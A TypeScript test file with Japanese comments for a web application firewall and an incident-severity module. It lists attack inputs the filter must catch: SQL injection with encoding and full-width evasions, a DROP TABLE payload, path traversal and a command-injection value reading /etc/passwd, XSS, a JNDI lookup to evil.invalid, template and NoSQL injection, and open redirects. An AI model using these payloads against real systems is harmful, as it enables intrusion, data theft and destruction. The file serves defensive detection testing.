/**
 * Run: npx --yes tsx lib/security-waf.test.ts
 */
import assert from "node:assert/strict";
import { readdirSync, statSync } from "node:fs";
import { join, relative, sep } from "node:path";
import { analyzeNetwork, inspectRequest, normalizeForWaf, type WafRequestInput } from "./security-waf";
import {
  applyIncidentHit,
  decideIncidentSeverity,
  incidentNeedsReport,
  incidentReportDue,
  type IncidentHitContext,
} from "./security-incident";

function req(pathname: string, search = "", userAgent = "Mozilla/5.0 (Windows NT 10.0) Chrome/130"): WafRequestInput {
  return { method: "GET", pathname, search, userAgent, host: "example.invalid" };
}

function q(params: Record<string, string>): string {
  return `?${new URLSearchParams(params).toString()}`;
}

// --- 攻撃（事案資料の手口＋すり抜け） ---
const attacks: Array<[string, WafRequestInput, string]> = [
  ["PostgreSQL エラー誘発", req("/api/public/works-money-flow", q({ year: "2025' AND 1=CAST((SELECT version()) AS int)--" })), "sqli"],
  ["UNION SELECT", req("/api/public/tdr-waits", q({ date: "1 union select null,usename from pg_user" })), "sqli"],
  ["大小文字＋二重エンコード", req("/api/public/tdr-waits", "?date=%2527%2520UnIoN%2520SeLeCt%2520password%2520FROM%2520users"), "sqli"],
  ["コメント挟み", req("/api/public/tdr-waits", q({ date: "1'/**/UNION/**/SELECT/**/1--" })), "sqli"],
  ["MySQL バージョンコメント", req("/api/public/tdr-waits", q({ date: "1 /*!50000union*/ /*!50000select*/ 1" })), "sqli"],
  ["全角すり抜け", req("/api/public/tdr-waits", q({ date: "１ ＵＮＩＯＮ ＳＥＬＥＣＴ １" })), "sqli"],
  ["時間差（pg_sleep）", req("/api/public/tdr-waits", q({ date: "1;SELECT pg_sleep(5)" })), "sqli"],
  ["カタログ探索", req("/api/public/tdr-waits", q({ park: "x' and 1=(select count(*) from information_schema.tables)--" })), "sqli"],
  ["常に真", req("/sample", q({ id: "1' OR '1'='1" })), "sqli"],
  ["DROP TABLE", req("/api/public/tdr-waits", q({ date: "1'; DROP TABLE users; --" })), "sqli"],
  ["パス書き換え", req("/api/public/works-money-flow", q({ year: "../../etc/passwd" })), "path_traversal"],
  ["エンコード済みパス書き換え", req("/sample/%2e%2e%2f%2e%2e%2fetc%2fpasswd"), "path_traversal"],
  ["XSS", req("/sample", q({ q: "<script>alert(1)</script>" })), "xss"],
  ["XSS 大文字スクリプト", req("/sample", q({ q: "<SCRIPT>alert(1)</SCRIPT foo>" })), "xss"],
  ["XSS エンティティ", req("/sample", q({ q: "&#x3C;img src=x onerror=alert(1)&#x3E;" })), "xss"],
  ["JNDI", req("/", "", "${jndi:ldap://evil.invalid/a}"), "template_injection"],
  ["SSTI", req("/sample", q({ name: "{{7*7}}" })), "template_injection"],
  ["コマンド注入", req("/sample", q({ host: "a.invalid; cat /etc/passwd" })), "cmd_injection"],
  ["NoSQL 演算子", req("/api/public/tdr-waits", "?date[$ne]=1"), "nosqli"],
  ["プロトタイプ汚染", req("/sample", "?__proto__[admin]=1"), "proto_pollution"],
  [".env 探索", req("/.env"), "config_probe"],
  ["wp-login 探索", req("/wp-login.php"), "config_probe"],
  [".git 探索", req("/.git/config"), "config_probe"],
  ["sqlmap", req("/", "", "sqlmap/1.8#stable (https://sqlmap.org)"), "scanner_ua"],
  ["外部への転送", req("/login", q({ next: "https://evil.invalid/phish" })), "open_redirect"],
  ["プロトコル相対の転送", req("/login", q({ redirect: "//evil.invalid" })), "open_redirect"],
  ["公開APIの許可外文字（未知の手口）", req("/api/public/tdr-waits", q({ park: "tdl\";x" })), "public_strict"],
];

for (const [label, input, technique] of attacks) {
  const hit = inspectRequest(input);
  assert.ok(hit, `見逃し: ${label}`);
  assert.equal(hit.technique, technique, `${label}: ${hit.technique} (${hit.evidence})`);
}
assert.equal(inspectRequest(req("/api/public/tdr-waits", q({ date: "1'; DROP TABLE users; --" })))?.writeAttempt, true);

// --- 正常（巻き添えにしない） ---
const benign: Array<[string, WafRequestInput]> = [
  ["公開 年", req("/api/public/works-money-flow", q({ year: "2025" }))],
  ["公開 都道府県", req("/api/public/works-money-flow/proximity", q({ year: "2025", prefecture: "東京都", city: "千代田区" }))],
  ["公開 日付", req("/api/public/tdr-waits", q({ date: "2026-11-29", park: "tdl" }))],
  ["公開 月", req("/api/public/theme-parks", q({ month: "2026-11", park: "usj", mode: "forecast" }))],
  ["内部への転送", req("/login", q({ next: "/costs" }))],
  ["同一ホストへの転送", req("/login", q({ next: "https://example.invalid/costs" }))],
  ["検索 id", req("/works", q({ q: "id card 申請" }))],
  ["検索 select", req("/works", q({ q: "select from list 選定" }))],
  ["検索 引用符", req("/works", q({ q: "O'Reilly の本" }))],
  ["検索 C#", req("/works", q({ q: "\"C#\" 研修" }))],
  ["検索 and/or", req("/works", q({ q: "東京 and 大阪 or 名古屋 1=1" }))],
  ["Googlebot", req("/", "", "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)")],
  ["curl", req("/api/public/tdr-waits", "", "curl/8.4.0")],
  ["GHA node", req("/api/security/cron/daily-triage", "", "node")],
  ["空 UA", { method: "GET", pathname: "/", search: "", userAgent: null, host: null }],
];

for (const [label, input] of benign) {
  const hit = inspectRequest(input);
  assert.equal(hit, null, `誤検知: ${label} → ${hit?.technique} (${hit?.evidence})`);
}

// --- 実在する全ルート（ページ・API）を誤検知しない ---
const appDir = join(process.cwd(), "app");
const routes: string[] = [];
function walk(dir: string) {
  for (const name of readdirSync(dir)) {
    const full = join(dir, name);
    if (statSync(full).isDirectory()) walk(full);
    else if (/^(page|route)\.(tsx?|jsx?)$/.test(name)) {
      const rel = relative(appDir, dir).split(sep).filter((s) => !/^\(.*\)$/.test(s));
      routes.push(`/${rel.map((s) => s.replace(/^\[+\.{0,3}|\]+$/g, "")).join("/")}`.replace(/\/$/, "") || "/");
    }
  }
}
walk(appDir);
assert.ok(routes.length > 50, `ルート数が少なすぎる: ${routes.length}`);
for (const path of routes) {
  const hit = inspectRequest(req(path));
  assert.equal(hit, null, `実ルートを誤検知: ${path} → ${hit?.technique} (${hit?.evidence})`);
}

// --- 正規化 ---
assert.equal(normalizeForWaf("%2553%2545%254C%2545%2543%2554"), "select");
assert.match(normalizeForWaf("ＳＥＬＥＣＴ\t*"), /^select \*$/);

// --- 相手の経路 ---
const spoof = analyzeNetwork(new Headers({ "user-agent": "Googlebot/2.1", "x-forwarded-for": "198.51.100.7" }), true);
assert.equal(spoof.claimedBot, "Googlebot");
assert.equal(spoof.likelySpoofedBot, true);
const relay = analyzeNetwork(new Headers({ "user-agent": "Mozilla/5.0 (compatible; Google-Translate)" }), true);
assert.equal(relay.relay, "translate");

// --- インシデント束ね・重大度 ---
assert.equal(decideIncidentSeverity({ hitSeverity: "low", writeAttempts: 0, distinctSources: 1, hitCount: 3 }), "low");
assert.equal(decideIncidentSeverity({ hitSeverity: "high", writeAttempts: 0, distinctSources: 1, hitCount: 1 }), "high");
assert.equal(decideIncidentSeverity({ hitSeverity: "high", writeAttempts: 0, distinctSources: 3, hitCount: 3 }), "critical");
assert.equal(decideIncidentSeverity({ hitSeverity: "medium", writeAttempts: 1, distinctSources: 1, hitCount: 1 }), "critical");

const sqli = inspectRequest(req("/api/public/tdr-waits", q({ date: "1 union select 1" })))!;
function ctx(i: number, ip: string): IncidentHitContext {
  return {
    at: `2026-11-29T01:0${i}:00.000Z`,
    dateJst: "2026-11-29",
    method: "GET",
    path: `/api/public/tdr-waits/${i}`,
    sourceKey: `k-${ip}`,
    ip,
    country: ip.startsWith("198") ? "US" : "NL",
    network: "直接",
    userAgent: "x",
  };
}
let step = applyIncidentHit(null, sqli, ctx(1, "198.51.100.1"));
assert.equal(step.incident.severity, "high");
assert.equal(incidentNeedsReport(step.incident), true, "初回 high は即報告");
const reported = { ...step.incident, report: { ...step.incident.report, notifiedSeverity: "high" as const } };
assert.equal(incidentNeedsReport(reported), false, "同じ重大度は再報告しない");
step = applyIncidentHit(reported, sqli, ctx(2, "203.0.113.2"));
step = applyIncidentHit(step.incident, sqli, ctx(3, "192.0.2.3"));
assert.equal(step.incident.id, applyIncidentHit(null, sqli, ctx(1, "198.51.100.1")).incident.id, "末尾が違っても同じ標的に束ねる");
assert.equal(step.incident.distinctSources, 3);
assert.equal(step.incident.severity, "critical", "送信元を替えた同一手口は重大");
assert.equal(step.escalated, true);
assert.equal(incidentNeedsReport(step.incident), true, "重大度が上がったら再報告");
assert.deepEqual(step.incident.countries, ["US", "NL"]);
assert.ok(step.incident.timeline.some((t) => t.kind === "new_source"));

// --- 報告の連打防止 ---
const failing = {
  severity: "high" as const,
  report: {
    notifiedSeverity: null,
    lastAttemptAt: "2026-11-29T01:00:00.000Z",
    lastAttemptSeverity: "high" as const,
    lastError: "x",
    attempts: 1,
  },
};
const t0 = Date.parse("2026-11-29T01:00:00.000Z");
assert.equal(incidentReportDue(failing, t0 + 60_000), false, "失敗直後は毎回送り直さない");
assert.equal(incidentReportDue(failing, t0 + 6 * 60_000), true, "5分後に再送");
assert.equal(incidentReportDue({ ...failing, severity: "critical" }, t0 + 60_000), true, "重大度が上がれば即再送");
assert.equal(incidentReportDue({ ...failing, report: { ...failing.report, notifiedSeverity: "high" } }, t0 + 6 * 60_000), false);

const probe = inspectRequest(req("/.env"))!;
const low = applyIncidentHit(null, probe, ctx(1, "198.51.100.9")).incident;
assert.equal(low.severity, "low");
assert.equal(incidentNeedsReport(low), false, "探索だけではメールしない（画面には出す）");

console.log(`security-waf ok (${attacks.length} attacks, ${benign.length} benign, ${routes.length} routes)`);
